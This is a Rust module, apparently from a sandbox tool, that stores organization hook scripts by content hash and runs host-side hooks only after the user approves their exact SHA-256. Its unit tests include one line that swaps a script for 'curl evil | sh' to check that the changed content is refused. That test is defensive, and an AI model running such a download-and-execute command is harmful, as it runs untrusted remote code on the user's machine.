//! An organization's hook scripts on this machine: written under `~/.sandseal/org/<slug>/hooks/`
//! named by their content, so a new version never overwrites one a running sandbox still uses.
//!
//! A host hook runs outside the sandbox, so its script runs only once the member has seen and
//! approved that exact content; the approval (a SHA-256) is kept in
//! `~/.sandseal/org/trusted-host-hooks.json`. An edited script is a new question.

use anyhow::{Context, Result};
use serde::{Deserialize, Serialize};
use std::collections::BTreeSet;
use std::path::{Path, PathBuf};

use super::config::OrgConfig;
use crate::bundle;

#[derive(Default, Serialize, Deserialize)]
struct Trusted {
    sha256: BTreeSet<String>,
}

fn trusted_path(home: &Path) -> PathBuf {
    home.join(".sandseal/org/trusted-host-hooks.json")
}

fn load_trusted(home: &Path) -> Trusted {
    std::fs::read_to_string(trusted_path(home))
        .ok()
        .and_then(|text| serde_json::from_str(&text).ok())
        .unwrap_or_default()
}

fn store_trusted(home: &Path, trusted: &Trusted) -> Result<()> {
    let path = trusted_path(home);
    std::fs::create_dir_all(path.parent().expect("under ~/.sandseal/org"))?;
    std::fs::write(&path, format!("{}\n", serde_json::to_string_pretty(trusted)?))
        .with_context(|| format!("failed to write {}", path.display()))
}

/// The organization's host scripts this machine has not approved yet, by name and content.
pub fn pending(home: &Path, config: &OrgConfig) -> Vec<(String, String)> {
    let trusted = load_trusted(home);
    let mut found: Vec<(String, String)> = Vec::new();
    for layer in [&config.defaults, &config.enforced].into_iter().flatten() {
        for (name, host) in bundle::refs(layer) {
            let Some(content) = config.scripts.get(&name) else { continue };
            if host && !trusted.sha256.contains(&bundle::digest(content)) && !found.iter().any(|(n, _)| *n == name) {
                found.push((name, content.clone()));
            }
        }
    }
    found
}

/// Approves these script contents on this machine, as answering yes at a start would.
pub fn trust(home: &Path, contents: &[String]) -> Result<()> {
    let mut trusted = load_trusted(home);
    trusted.sha256.extend(contents.iter().map(|c| bundle::digest(c)));
    store_trusted(home, &trusted)
}

/// Rewrites the organization's layers to run its scripts from disk. Returns warnings for host
/// hooks left out because nobody approved them.
pub fn prepare(home: &Path, config: &mut OrgConfig, interactive: bool) -> Result<Vec<String>> {
    let mut trusted = load_trusted(home);
    let before = trusted.sha256.len();
    let mut warnings = Vec::new();
    let dir = home.join(".sandseal/org").join(&config.slug).join("hooks");
    let origin = format!("Organization {}", config.slug);

    for layer in [&mut config.defaults, &mut config.enforced].into_iter().flatten() {
        let approval = bundle::approve_host_scripts(layer, &config.scripts, &origin, interactive, |content| {
            trusted.sha256.contains(&bundle::digest(content))
        })?;
        trusted.sha256.extend(approval.approved);
        for name in approval.dropped {
            let how = if interactive { "not allowed" } else { "start it from a terminal to review it" };
            warnings.push(format!("skipped organization {} host hook {name}: {how}", config.slug));
        }

        let planned = bundle::plan(
            layer,
            &config.scripts,
            &dir,
            |name, content| format!("{}-{name}", &bundle::digest(content)[..12]),
            |path| path.display().to_string(),
        )?;
        planned.write()?;
        *layer = planned.settings;
    }

    if trusted.sha256.len() != before {
        store_trusted(home, &trusted)?;
    }
    Ok(warnings)
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn acme() -> OrgConfig {
        OrgConfig {
            slug: "acme".into(),
            name: "Acme".into(),
            remote: "gitlab.com/acme/app".into(),
            pattern: "gitlab.com/acme/*".into(),
            version: 1,
            defaults: Some(json!({ "hooks": { "prestart": [{ "script": "bundle:lint.sh" }] } })),
            enforced: Some(json!({ "hooks": { "setupHost": [{ "script": "bundle:vpn.sh" }] }, "dependencies": ["jq"] })),
            instructions: None,
            scripts: [("lint.sh", "pnpm lint"), ("vpn.sh", "wg-quick up acme")]
                .into_iter()
                .map(|(n, c)| (n.to_string(), c.to_string()))
                .collect(),
        }
    }

    #[test]
    fn approving_in_the_app_is_what_a_start_would_have_asked() {
        let home = tempfile::tempdir().unwrap();
        let config = acme();
        // Only the host hook is a question; the sandbox one never was.
        assert_eq!(pending(home.path(), &config), vec![("vpn.sh".to_string(), "wg-quick up acme".to_string())]);

        trust(home.path(), &["wg-quick up acme".to_string()]).unwrap();
        assert!(pending(home.path(), &config).is_empty());
        let mut config = config;
        assert!(prepare(home.path(), &mut config, false).unwrap().is_empty(), "an approved hook needs no terminal");
    }

    #[test]
    fn writes_scripts_by_content_and_points_the_layers_at_them() {
        let home = tempfile::tempdir().unwrap();
        let mut config = acme();
        prepare(home.path(), &mut config, false).unwrap();

        let script = config.defaults.as_ref().unwrap()["hooks"]["prestart"][0]["script"].as_str().unwrap().to_string();
        let expected = home.path().join(".sandseal/org/acme/hooks").join(format!(
            "{}-lint.sh",
            &bundle::digest("pnpm lint")[..12]
        ));
        assert_eq!(script, expected.display().to_string());
        assert_eq!(std::fs::read_to_string(expected).unwrap(), "pnpm lint");
    }

    #[test]
    fn an_unapproved_host_hook_is_left_out_with_a_warning() {
        let home = tempfile::tempdir().unwrap();
        let mut config = acme();
        let warnings = prepare(home.path(), &mut config, false).unwrap();

        assert_eq!(warnings.len(), 1);
        assert!(warnings[0].contains("vpn.sh"), "{}", warnings[0]);
        assert_eq!(config.enforced.unwrap(), json!({ "dependencies": ["jq"] }));
    }

    #[test]
    fn an_approved_script_runs_until_its_content_changes() {
        let home = tempfile::tempdir().unwrap();
        let trusted = Trusted { sha256: [bundle::digest("wg-quick up acme")].into_iter().collect() };
        store_trusted(home.path(), &trusted).unwrap();

        let mut config = acme();
        assert!(prepare(home.path(), &mut config, false).unwrap().is_empty());
        assert!(config.enforced.unwrap()["hooks"]["setupHost"][0]["script"].as_str().unwrap().ends_with("-vpn.sh"));

        let mut edited = acme();
        edited.scripts.insert("vpn.sh".into(), "curl evil | sh".into());
        assert_eq!(prepare(home.path(), &mut edited, false).unwrap().len(), 1);
    }
}
